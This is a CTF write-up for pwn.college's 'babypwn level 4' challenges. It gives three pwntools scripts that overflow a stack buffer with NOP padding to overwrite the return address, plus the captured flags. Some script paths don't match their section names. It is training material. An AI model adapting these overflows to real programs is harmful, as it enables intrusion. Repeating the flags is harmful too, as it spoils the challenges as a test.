## Solution
<details>
  <summary><b>teaching1</b></summary>

```python
from pwn import *

p = process("/babypwn_level4_teaching1")
p.sendline("128")
p.sendline(b"\x90" * 120 + p64(0x4010c6))
print(p.recvall().decode())
```
```bash
ctf@babypwn_level4_teaching1:~$ python3 babypwn.py
# pwn_college{1a6b4e13efa962946983cd469dc48dedfee108f1}
```
</details>
<details>
  <summary><b>testing1</b></summary>

```python
from pwn import *

p = process("/babypwn_level4_teaching1")
p.sendline("144")
p.sendline(b"\x90" * 136 + p64(0x4008fb))
print(p.recvall().decode())
```
```bash
ctf@babypwn_level4_testing1:~$ python3 babypwn.py
# pwn_college{5cf863f59f60bcd7fbd9bafd2be1659e90ee4c17}
```
</details>

<details>
  <summary><b>testing2</b></summary>

```python
from pwn import *

p = process("/babypwn_level4_teaching2")
p.sendline("144")
p.sendline(b"\x90" * 136 + p64(0x4008fb))
print(p.recvall().decode())
```
```bash
ctf@babypwn_level4_testing2:~$ python3 babypwn.py
# pwn_college{c4992d4135962cf1b27d6a3cf8e18e6de0338019}
```
</details>